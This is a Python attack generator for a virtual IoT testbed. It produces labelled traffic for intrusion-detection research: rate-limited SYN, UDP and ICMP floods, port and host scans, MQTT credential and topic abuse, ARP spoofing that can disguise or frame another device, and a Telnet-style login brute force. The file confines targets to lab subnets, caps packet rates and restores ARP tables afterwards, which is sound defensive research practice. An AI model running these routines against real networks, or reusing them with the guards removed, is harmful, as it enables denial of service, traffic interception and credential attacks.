"""Bounded attack generator for the virtual testbed.

One container, several families selected by ATTACK_FAMILY (the same file also runs inside a
benign device's container for the attacker-identity control, ADR-009):

  flood_tcp  : a rate-limited TCP SYN flood against a target (the broker, reached through
               the gateway). Half-open SYNs with varied source ports and sequence numbers.
  scan_port  : a TCP connect() scan of a port range on one device, sequential, one try each.
  flood_udp  : rate-limited UDP datagrams (random source port, 64-byte payload) to TARGET_PORT.
  flood_icmp : rate-limited ICMP echo requests to TARGET_IP.
  scan_host  : ICMP echo + implicit ARP sweep of SWEEP_CIDRS (default 10.10.1.0/24 and the broker).
  mqtt_auth_abuse  : repeated MQTT CONNECTs with wrong credentials to the authenticated listener.
  mqtt_topic_abuse : MQTT subscribe/publish to topics the client id is not allowed to use (broker ACL).
  arp_spoof  : ARP replies that claim ARP_CLAIM_IP (the gateway) for this container's own MAC, to everyone or only to
               ARP_VICTIM_IP. The right address is sent afterwards; if it cannot be learned first, nothing is sent.
  login_bruteforce : password guesses against a camera's Telnet-like login (devices/login_service.py), RATE_PPS connections per
               second (at most 20) in parallel, LOGIN_TRIES guesses on each. Made-up words only, never the right password.
  none       : no attack at all (benign-only control); with ATTACK_BENIGN_PHASE=1 the container
               only runs its benign phases and logs no *_begin/*_end event.

ATTACK_BENIGN_PHASE=1 makes the container also publish benign MQTT under its own identity for
BENIGN_AFTER_S seconds after the attack and during the START_OFFSET_S wait before it, so the
attacker address is not a label proxy. Phase markers are `benign_phase_start/stop`, never *_begin.
BENIGN_MIX=1 makes that phase heavy and varied: many short MQTT sessions (1-4 messages), CoAP GETs
to COAP_PEER and Modbus register reads from MODBUS_PEER, so the attacker's benign flow count is
comparable to its attack flow count (docs/handover/ws3-identity-splits.md, blocker 1). Every
BENIGN_AUTH_EVERY-th session of the mix is a valid login on the authenticated listener.

ATTACK_SPORTS="lo-hi" confines the source ports of flood_tcp, flood_udp and scan_port to a range below the
kernel's ephemeral range. The scenario repeats it as the label window's attacker_port_range, so the
same device's concurrent benign session to the same target is not labelled attack.

Both are deliberately small so the laptop is never harmed:
  - the flood rate is RATE_PPS, hard-capped at MAX_PPS (default ceiling 200);
  - the attack starts at START_OFFSET_S after the container starts and lasts ATTACK_DURATION_S,
    then stops. The scenario file's label_windows is the ground truth for that window; this
    attacker logs start/stop and counts so the window can be confirmed, never invented.

The container is attached to iot_lan only. It default-routes through the gateway (like the
devices) to reach the broker, and has no direct route to the upstream network.

Every event is one JSON line on stdout (ground truth, ADR-003). Deterministic from SEED.
"""
import errno
import json
import os
import random
import socket
import time
from ipaddress import ip_address, ip_network

ATTACK_FAMILY = os.environ.get("ATTACK_FAMILY", "flood_tcp")
DEVICE_ID = os.environ.get("DEVICE_ID", "attacker-01")
TARGET_IP = os.environ.get("TARGET_IP", "10.10.2.10")
TARGET_PORT = int(os.environ.get("TARGET_PORT", "1883"))
START_OFFSET_S = float(os.environ.get("START_OFFSET_S", "20"))
DURATION_S = float(os.environ.get("ATTACK_DURATION_S", "20"))
RATE_PPS = float(os.environ.get("RATE_PPS", "50"))
MAX_PPS = float(os.environ.get("MAX_PPS", "200"))          # hard ceiling so the host is safe
SCAN_PORT_LO = int(os.environ.get("SCAN_PORT_LO", "1"))
SCAN_PORT_HI = int(os.environ.get("SCAN_PORT_HI", "1024"))
SEED = int(os.environ.get("SEED", "1"))
BROKER_HOST = os.environ.get("BROKER_HOST", "10.10.2.10")
AUTH_PORT = int(os.environ.get("AUTH_PORT", "1884"))          # authenticated mosquitto listener
BENIGN_MQTT_PORT = int(os.environ.get("BENIGN_MQTT_PORT", "1883"))  # anonymous listener the benign phase uses
SWEEP_CIDRS = os.environ.get("SWEEP_CIDRS", "10.10.1.0/24,10.10.2.10/32")
SWEEP_ROUNDS = int(os.environ.get("SWEEP_ROUNDS", "2"))
BENIGN_PHASE = os.environ.get("ATTACK_BENIGN_PHASE", "0") == "1"
BENIGN_AFTER_S = float(os.environ.get("BENIGN_AFTER_S", "20"))
BENIGN_PERIOD_S = float(os.environ.get("BENIGN_PERIOD_S", "2.0"))
BENIGN_MIX = os.environ.get("BENIGN_MIX", "0") == "1"
BENIGN_AUTH_EVERY = int(os.environ.get("BENIGN_AUTH_EVERY", "25"))
COAP_PEER = os.environ.get("COAP_PEER") or BROKER_HOST.rsplit(".", 1)[0] + ".32"       # upstream services: an iot_lan peer would not cross the gateway
ARP_CLAIM_IP = os.environ.get("ARP_CLAIM_IP") or "10.10.1.254"
ARP_VICTIM_IP = os.environ.get("ARP_VICTIM_IP", "")         # empty: broadcast
ARP_OPS = tuple(int(x) for x in (os.environ.get("ARP_OPS") or "2").split(",") if x.strip())  # forged messages, cycled: 2 reply, 1 request
ARP_TWO_WAY = os.environ.get("ARP_TWO_WAY", "0") == "1"     # also tell the gateway the victim is at our MAC (needs one victim)
ARP_DISGUISE = os.environ.get("ARP_DISGUISE", "")          # "", "sender" (forge the Ethernet source), "framed" (also claim that device's MAC)
ARP_DISGUISE_IP = os.environ.get("ARP_DISGUISE_IP", "")    # the other device whose MAC is borrowed
MODBUS_PEER = os.environ.get("MODBUS_PEER") or BROKER_HOST.rsplit(".", 1)[0] + ".22"
SPORTS = tuple(int(p) for p in (os.environ.get("ATTACK_SPORTS") or "1024-65535").split("-"))
SCAN_BIND = bool(os.environ.get("ATTACK_SPORTS"))           # connect() scans pick a kernel port unless a range is set
ICMP_RANDOM_ID = os.environ.get("ICMP_RANDOM_ID", "0") == "1"  # pre-phase-3 behaviour: a new echo id per packet
LOGIN_TRIES = int(os.environ.get("LOGIN_TRIES", "1"))        # guesses per connection; the service hangs up after 3
LOGIN_WORDS = ("admin", "123456", "letmein", "password", "camera-2020", "administrator", "iot-demo-admin", "changeme-please")  # as long as the right one, too
MAX_LOGIN_PPS = 20.0                                        # a connection stays open for up to 9 s: at most about 180 at once
CLIENT_ID = os.environ.get("ATTACK_CLIENT_ID") or DEVICE_ID  # topic abuse from a device that keeps its own session
# Testbed-only credentials (broker password file is built from the first pair in brokers/Dockerfile).
GOOD_USER, GOOD_PASS = "operator", "iot-demo-pass"

rng = random.Random(SEED)


def log(event, **kw):
    print(json.dumps({"ts": time.time(), "device_id": DEVICE_ID, "event": event, **kw}) + "\n", end="", flush=True)  # one write per line: two threads (paho) or processes must not interleave events


MAX_LAG = 2  # intervals a late sender may catch up back to back; older backlog is dropped


def paced_loop(interval, duration, send_one, clock=time.monotonic, sleep=time.sleep):
    """Call send_one(n) against absolute deadlines (start + n * interval) until start + duration, so the
    time a send takes is not added to the period. Returns (sent, elapsed_s)."""
    start = due = clock()
    end = start + duration
    sent = 0
    while max(due, clock()) < end - 1e-9:
        send_one(sent)
        sent += 1
        due = max(due + interval, clock() - MAX_LAG * interval)
        sleep(max(0.0, min(due, end) - clock()))
    return sent, clock() - start


def send_flood(build, begin):
    """Run one flood over a single reused L3 socket (scapy send() opens and closes one per packet,
    about 27 ms). Same socket class as send(), so the frames differ only in timing."""
    from scapy.all import conf

    pps = min(RATE_PPS, MAX_PPS)
    sock = conf.L3socket()
    log("flood_begin", **begin, rate_pps=pps, duration_s=DURATION_S)

    def one(n):
        sock.send(build(n))
        if (n + 1) % 100 == 0:
            log("flood_progress", sent=n + 1)

    try:
        sent, elapsed = paced_loop(paced(RATE_PPS), DURATION_S, one)
    finally:
        sock.close()
    log("flood_end", sent=sent, requested_pps=pps, achieved_pps=round(sent / elapsed, 3), elapsed_s=round(elapsed, 3))


def syn_flood():
    """Rate-limited SYN flood. Bounded by rate and duration."""
    from scapy.all import IP, TCP  # imported here so scan_port needs no scapy

    send_flood(lambda n: IP(dst=TARGET_IP) / TCP(sport=rng.randint(*SPORTS), dport=TARGET_PORT,
                                                flags="S", seq=rng.randint(0, 2**32 - 1)),
               {"target": TARGET_IP, "port": TARGET_PORT})


def port_scan():
    """TCP connect() scan of one device's port range, sequential, one attempt per port."""
    pps = min(RATE_PPS, MAX_PPS)
    interval = 1.0 / pps
    open_ports, tried = [], 0
    log("scan_begin", target=TARGET_IP, port_lo=SCAN_PORT_LO, port_hi=SCAN_PORT_HI, rate_pps=pps)
    deadline = time.time() + DURATION_S
    for port in range(SCAN_PORT_LO, SCAN_PORT_HI + 1):
        if time.time() >= deadline:
            log("scan_truncated", reason="duration_reached", last_port=port)
            break
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(0.3)
        if SCAN_BIND:
            s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            s.bind(("", SPORTS[0] + tried % (SPORTS[1] - SPORTS[0] + 1)))
        rc = s.connect_ex((TARGET_IP, port))
        s.close()
        tried += 1
        if rc == 0:
            open_ports.append(port)
            log("scan_open", port=port)
        time.sleep(interval)
    log("scan_end", tried=tried, open_ports=open_ports)


def paced(pps):
    """Seconds between operations; pps is always clamped to MAX_PPS (host safety)."""
    return 1.0 / min(pps, MAX_PPS)


def flood(kind):
    """UDP and ICMP floods: one packet per deadline."""
    from scapy.all import ICMP, IP, UDP, Raw

    echo_id = rng.randint(0, 65535)  # one id per flood, seq increments, as common ping tools do

    def build(n):
        if kind == "udp":
            return IP(dst=TARGET_IP) / UDP(sport=rng.randint(*SPORTS), dport=TARGET_PORT) / Raw(rng.randbytes(64))
        return IP(dst=TARGET_IP) / ICMP(id=rng.randint(0, 65535) if ICMP_RANDOM_ID else echo_id, seq=n & 0xFFFF) / Raw(rng.randbytes(56))

    send_flood(build, {"kind": kind, "target": TARGET_IP, "port": TARGET_PORT})


def host_sweep():
    """Sweep SWEEP_CIDRS: broadcast ARP who-has for on-link addresses (L2, never blocks on an absent
    host; scapy L3 sends to absent on-link hosts wait on kernel ARP, ~1 host/s, see E-WS1-04-fail),
    ICMP echo for routed addresses (the broker, through the gateway)."""
    from scapy.all import ARP, ICMP, IP, Ether, send, sendp

    own = os.environ.get("OWN_IP", "10.10.1.66")
    lan = ip_network(os.environ.get("OWN_NET") or own + "/24", strict=False)
    targets = [str(h) for c in SWEEP_CIDRS.split(",") for h in (ip_network(c, strict=False).hosts()) if str(h) != own]
    interval = paced(RATE_PPS)
    deadline = time.time() + DURATION_S
    arp = icmp = 0
    log("sweep_begin", cidrs=SWEEP_CIDRS, hosts=len(targets), rounds=SWEEP_ROUNDS, rate_pps=min(RATE_PPS, MAX_PPS))
    for rnd in range(SWEEP_ROUNDS):
        for t in targets:
            if time.time() >= deadline:
                log("sweep_truncated", reason="duration_reached", round=rnd)
                log("sweep_end", arp_probes=arp, icmp_probes=icmp)
                return
            if ip_address(t) in lan:
                sendp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(op=1, psrc=own, pdst=t), verbose=0)
                arp += 1
            else:
                send(IP(dst=t) / ICMP(id=rnd, seq=icmp & 0xFFFF), verbose=0)
                icmp += 1
            time.sleep(interval)
    log("sweep_end", arp_probes=arp, icmp_probes=icmp)


def _lenstr(b):
    return len(b).to_bytes(2, "big") + b


def next_port(n):
    """n-th source port of the confined range."""
    return SPORTS[0] + n % (SPORTS[1] - SPORTS[0] + 1)


def mqtt_auth_abuse():
    """Hand-built MQTT 3.1.1 CONNECT with a wrong password, one TCP connection per attempt."""
    users = ["admin", "root", "mqtt", GOOD_USER]          # a real username with wrong passwords too
    words = ["admin", "password", "123456", "mqtt", "letmein", "iot", "secret"]  # never GOOD_PASS
    interval = paced(RATE_PPS)
    deadline = time.time() + DURATION_S
    tried = refused = used = in_use = 0
    log("auth_abuse_begin", target=TARGET_IP, port=AUTH_PORT, attempts_per_s=min(RATE_PPS, MAX_PPS))
    while time.time() < deadline:
        u, p = rng.choice(users), rng.choice(words)
        body = b"\x00\x04MQTT\x04\xc2\x00\x1e" + _lenstr(f"abuse-{tried}".encode()) + _lenstr(u.encode()) + _lenstr(p.encode())
        while True:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(1.0)
            if not SCAN_BIND:
                break
            try:
                s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
                s.bind(("", next_port(used)))
                used += 1
                break
            except OSError as e:
                if e.errno != errno.EADDRINUSE:
                    raise
                used += 1; in_use += 1
                s.close()
        try:
            s.connect((TARGET_IP, AUTH_PORT))
            s.sendall(b"\x10" + bytes([len(body)]) + body)
            ack = s.recv(4)
            if len(ack) == 4 and ack[3] != 0:
                refused += 1
        except OSError:
            pass
        finally:
            s.close()
        tried += 1
        if tried % 25 == 0:
            log("auth_abuse_progress", tried=tried, refused=refused)
        time.sleep(interval)
    log("auth_abuse_end", tried=tried, refused=refused, **({"ports_in_use": in_use} if SCAN_BIND else {}))


def mqtt_topic_abuse():
    """Each round: a fresh anonymous connection that subscribes to and publishes on topics the
    broker ACL (home/<client id>/#) does not allow, including another device's command topic."""
    import paho.mqtt.client as mqtt

    forbidden = ["admin/config", "factory/plc-01/setpoint", "home/smart-plug-01/cmd", "home/temp-sensor-01/cmd"]
    interval = paced(RATE_PPS)
    deadline = time.time() + DURATION_S
    rounds = denied_ops = used = in_use = 0
    log("topic_abuse_begin", target=TARGET_IP, port=TARGET_PORT, rounds_per_s=min(RATE_PPS, MAX_PPS))
    while time.time() < deadline:
        c = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2, client_id=CLIENT_ID, clean_session=True)
        try:
            while True:
                bind = {"bind_port": next_port(used)} if SCAN_BIND else {}
                used += 1
                try:
                    c.connect(TARGET_IP, TARGET_PORT, keepalive=10, **bind)
                    break
                except OSError as e:
                    if not bind or e.errno != errno.EADDRINUSE:
                        raise
                    in_use += 1
            c.loop_start()
            c.subscribe("$SYS/#"); c.subscribe("admin/#")
            for t in rng.sample(forbidden, 2):
                c.publish(t, json.dumps({"on": True, "req_id": rounds}), qos=0)
                denied_ops += 1
            denied_ops += 2
            time.sleep(0.3)
        except OSError as e:
            log("topic_abuse_error", error=str(e))
        finally:
            c.loop_stop(); c.disconnect()
        rounds += 1
        time.sleep(interval)
    log("topic_abuse_end", rounds=rounds, denied_ops_attempted=denied_ops, **({"ports_in_use": in_use} if SCAN_BIND else {}))


def coap_get():
    """One confirmable CoAP GET /sensor/temp from a fresh source port; True on a 2.05 reply."""
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
        s.settimeout(1.0)
        s.sendto(b"\x40\x01" + rng.randbytes(2) + b"\xb6sensor\x04temp", (COAP_PEER, 5683))
        return s.recv(1500)[1] == 0x45


def modbus_read():
    """One Modbus TCP session: read holding registers 0..3, close; True on a normal reply."""
    with socket.create_connection((MODBUS_PEER, 502), timeout=1.0) as s:
        s.sendall(rng.randbytes(2) + b"\x00\x00\x00\x06\x01\x03\x00\x00\x00\x04")
        return s.recv(260)[7:9] == b"\x03\x08"


def benign_mix_phase(seconds, tag):
    """Heavy benign phase (BENIGN_MIX): each step is one short legitimate session, with jitter."""
    import paho.mqtt.publish as publish

    log("benign_phase_start", phase=tag, seconds=seconds, mix=True)
    deadline = time.time() + seconds
    n = {"mqtt": 0, "mqtt_auth": 0, "coap": 0, "modbus": 0}
    step = 0
    while time.time() < deadline:
        kind = "mqtt_auth" if step % BENIGN_AUTH_EVERY == 0 else rng.choices(["mqtt", "coap", "modbus"], [8, 1, 1])[0]
        try:
            if kind == "coap":
                ok, msgs = coap_get(), 1
            elif kind == "modbus":
                ok, msgs = modbus_read(), 1
            else:
                auth = kind == "mqtt_auth"
                topic = f"ops/{DEVICE_ID}/hello" if auth else f"home/{DEVICE_ID}/state"
                msgs = rng.randint(1, 4)
                publish.multiple([(topic, json.dumps({"seq": step, "m": m, "ts": time.time()}), 0, False) for m in range(msgs)],
                                 hostname=BROKER_HOST, port=AUTH_PORT if auth else BENIGN_MQTT_PORT, client_id=DEVICE_ID,
                                 auth={"username": GOOD_USER, "password": GOOD_PASS} if auth else None)
                ok = True
            if ok:
                n[kind] += 1
                log("benign_session", phase=tag, kind=kind, msgs=msgs, step=step)
            else:
                log("benign_error", kind=kind, error="unexpected reply")
        except OSError as e:
            log("benign_error", kind=kind, error=str(e))
        step += 1
        time.sleep(max(0.05, rng.gauss(BENIGN_PERIOD_S, BENIGN_PERIOD_S * 0.3)))
    log("benign_phase_stop", phase=tag, sessions=n)


def benign_phase(seconds, tag):
    """Benign MQTT under this container's own identity: short connect-publish-disconnect
    sessions to the anonymous listener (allowed topics only) and, once, a valid authenticated
    session on the auth listener, so attacker address, client id and port 1884 all occur in benign flows."""
    if BENIGN_MIX:
        return benign_mix_phase(seconds, tag)
    import paho.mqtt.publish as publish

    log("benign_phase_start", phase=tag, seconds=seconds)
    deadline = time.time() + seconds
    n = 0
    authed = False
    while time.time() < deadline:
        try:
            if not authed:
                publish.single(f"ops/{DEVICE_ID}/hello", json.dumps({"n": n}), hostname=BROKER_HOST, port=AUTH_PORT,
                               client_id=DEVICE_ID, auth={"username": GOOD_USER, "password": GOOD_PASS})
                authed = True
                log("benign_auth_publish", phase=tag)
            publish.single(f"home/{DEVICE_ID}/state", json.dumps({"seq": n, "ts": time.time()}),
                           hostname=BROKER_HOST, port=BENIGN_MQTT_PORT, client_id=DEVICE_ID)
            log("benign_publish", phase=tag, seq=n)
        except OSError as e:
            log("benign_error", error=str(e))
        n += 1
        time.sleep(max(0.2, rng.gauss(BENIGN_PERIOD_S, BENIGN_PERIOD_S * 0.3)))
    log("benign_phase_stop", phase=tag, publishes=n)


def relays():
    """Does this host forward other devices' packets? Set by the compose file, not by the attack (ADR-015)."""
    try:
        with open("/proc/sys/net/ipv4/ip_forward") as f:
            return f.read().strip() == "1"
    except OSError:
        return False


def arp_spoof():
    """Forged ARP for DURATION_S, then the true addresses. own_mac in the log is the ground truth.

    Variants (COV-2 protocol): replies and/or requests, cycled through ARP_OPS; a two-way attack that also tells the
    gateway the victim is at our MAC (ARP_TWO_WAY, one victim only); and a disguise that sends from another device's
    MAC, "sender" (Ethernet source only, so the fact names nobody) or "framed" (that device's MAC is claimed too, so
    the fact accuses it). The repair always restores the true addresses under our own identity."""
    from scapy.all import ARP, Ether, conf, get_if_hwaddr, getmacbyip, sendp

    own_ip = os.environ.get("OWN_IP", "10.10.1.66")
    lan = ip_network(os.environ.get("OWN_NET") or own_ip + "/24", strict=False)
    for ip in filter(None, (ARP_CLAIM_IP, ARP_VICTIM_IP)):   # beyond the own subnet the router's MAC would be learned and "repaired" to
        if ip_address(ip) not in lan or ip in (own_ip, ARP_CLAIM_IP if ip is ARP_VICTIM_IP else None):
            raise SystemExit(f"attack.py: {ip} is not another device of the own subnet, nothing sent")
    if ARP_TWO_WAY and not ARP_VICTIM_IP:
        raise SystemExit("attack.py: a two-way attack needs one victim, not broadcast; nothing sent")
    own, true = get_if_hwaddr(conf.iface), getmacbyip(ARP_CLAIM_IP)
    victim_mac = getmacbyip(ARP_VICTIM_IP) if ARP_VICTIM_IP else "ff:ff:ff:ff:ff:ff"
    sender = forged = own
    if ARP_DISGUISE:
        in_lan = ARP_DISGUISE_IP and ip_address(ARP_DISGUISE_IP) in lan
        dmac = getmacbyip(ARP_DISGUISE_IP) if in_lan else None
        if not dmac or dmac == own or ARP_DISGUISE_IP in (own_ip, ARP_CLAIM_IP, ARP_VICTIM_IP):
            log("error", reason="disguise device not resolved in the subnet; nothing sent", disguise_ip=ARP_DISGUISE_IP)
            return
        sender = dmac                                        # the Ethernet source we forge
        forged = dmac if ARP_DISGUISE == "framed" else own  # "framed" also claims that device's MAC, so the fact accuses it
    if not true or not victim_mac or true == own:
        log("error", reason="address not resolved, so it could not be repaired; nothing sent", claimed_ip=ARP_CLAIM_IP, victim_ip=ARP_VICTIM_IP)
        return
    c = {"frames": 0, "visible": 0}

    def one(op, src, dst_mac, hwsrc, psrc, pdst):
        sendp(Ether(src=src, dst=dst_mac) / ARP(op=op, hwsrc=hwsrc, psrc=psrc, hwdst=dst_mac, pdst=pdst), verbose=0)
        c["frames"] += 1
        c["visible"] += dst_mac in ("ff:ff:ff:ff:ff:ff", true)   # the gateway sees broadcasts and frames sent to it

    def forge(i):
        op = ARP_OPS[i % len(ARP_OPS)]
        one(op, sender, victim_mac, forged, ARP_CLAIM_IP, ARP_VICTIM_IP or ARP_CLAIM_IP)   # victim(s): the gateway is at us
        if ARP_TWO_WAY:
            one(op, sender, true, forged, ARP_VICTIM_IP, ARP_CLAIM_IP)                      # gateway: the victim is at us

    def repair():
        one(2, own, victim_mac, true, ARP_CLAIM_IP, ARP_VICTIM_IP or ARP_CLAIM_IP)
        if ARP_TWO_WAY:
            one(2, own, true, victim_mac, ARP_VICTIM_IP, ARP_CLAIM_IP)   # reuse the resolved MAC: re-resolving here can fail and re-poison the gateway

    log("arpspoof_begin", claimed_ip=ARP_CLAIM_IP, claimed_mac=true, own_mac=own, forged_mac=forged, sender_mac=sender,
        victim_ip=ARP_VICTIM_IP or "broadcast", two_way=ARP_TWO_WAY, relay=relays(), ops=list(ARP_OPS), rate_pps=min(RATE_PPS, MAX_PPS))
    try:
        paced_loop(paced(RATE_PPS), DURATION_S, forge)
    finally:
        log("arpspoof_end", frames=c["frames"], visible=c["visible"])
        for _ in range(4):       # Linux ignores a changed address for 1 s after the last change
            time.sleep(1.2)
            repair()
        log("arp_repair_sent", claimed_ip=ARP_CLAIM_IP, mac=true)


def login_bruteforce():
    """Every connection has its own thread: the service answers a wrong password only after a pause, so guessing one after
    the other would set the pace. SEED fixes the credentials; source ports go up from the start of ATTACK_SPORTS."""
    import threading
    from itertools import count

    users = ("admin", "root", "user", GOOD_USER)           # a real username with wrong passwords too
    done, errors, threads, used, rate = [], [], [], count(), min(RATE_PPS, MAX_PPS, MAX_LOGIN_PPS)

    def until(s, *ends):
        got = b""
        while not got.endswith(ends) and (part := s.recv(256)):
            got += part
        return got

    def guess(s, pairs):
        try:
            with s:
                s.connect((TARGET_IP, TARGET_PORT))
                until(s, b"login: ")
                for user, word in pairs:
                    s.sendall(user.encode() + b"\r\n")
                    until(s, b"Password: ")
                    s.sendall(word.encode() + b"\r\n")
                    done.append(b"incorrect" in until(s, b"login: ", b"$ "))
        except OSError as e:
            errors.append(str(e))

    def one(_):
        while True:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(10)
            if not SCAN_BIND:
                break
            try:
                s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
                s.bind(("", next_port(next(used))))
                break
            except OSError as e:
                s.close()
                if e.errno != errno.EADDRINUSE:
                    raise
        threads.append(threading.Thread(target=guess, args=(s, [(rng.choice(users), rng.choice(LOGIN_WORDS)) for _ in range(LOGIN_TRIES)])))
        threads[-1].start()

    log("bruteforce_begin", target=TARGET_IP, port=TARGET_PORT, connections_per_s=rate, tries=LOGIN_TRIES)
    try:
        paced_loop(paced(rate), DURATION_S, one)
    finally:
        for t in threads:
            t.join()
        time.sleep(0.2)                                    # the last connection's closing packets belong to the attack
        log("bruteforce_end", connections=len(threads), guesses=len(done), refused=sum(done), errors=errors[:5], failed=len(errors))


# The subnets the compose files create (default, condition C). New lab networks are added here, not by environment.
LAB_NETS = tuple(map(ip_network, ("10.10.1.0/24", "10.10.2.0/24", "10.20.31.0/24", "10.20.47.0/24")))


def lab_only(*targets):
    """Stop unless every address or CIDR (comma lists allowed) lies inside a lab network."""
    for t in ",".join(targets).split(","):
        try:
            ok = any(ip_network(t, strict=False).subnet_of(n) for n in LAB_NETS)
        except (ValueError, TypeError):
            ok = False
        if not ok:
            raise SystemExit(f"attack.py: {t!r} is outside the lab networks, nothing sent")


def main():
    lab_only(TARGET_IP, SWEEP_CIDRS, BROKER_HOST, COAP_PEER, MODBUS_PEER, ARP_CLAIM_IP, ARP_VICTIM_IP or ARP_CLAIM_IP, ARP_DISGUISE_IP or ARP_CLAIM_IP)
    log("start", family=ATTACK_FAMILY, start_offset_s=START_OFFSET_S, seed=SEED)
    if BENIGN_PHASE:
        benign_phase(START_OFFSET_S, "before")
    else:
        time.sleep(START_OFFSET_S)  # the scenario's label_window start_offset_s matches this
    fn = {"flood_tcp": syn_flood, "scan_port": port_scan, "flood_udp": lambda: flood("udp"),
          "flood_icmp": lambda: flood("icmp"), "scan_host": host_sweep, "mqtt_auth_abuse": mqtt_auth_abuse,
          "mqtt_topic_abuse": mqtt_topic_abuse, "arp_spoof": arp_spoof, "login_bruteforce": login_bruteforce, "none": lambda: log("no_attack")}.get(ATTACK_FAMILY)
    if fn is None:
        log("error", reason="unknown ATTACK_FAMILY", family=ATTACK_FAMILY)
    else:
        fn()
    if BENIGN_PHASE:
        benign_phase(BENIGN_AFTER_S, "after")
    log("stop")


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        pass
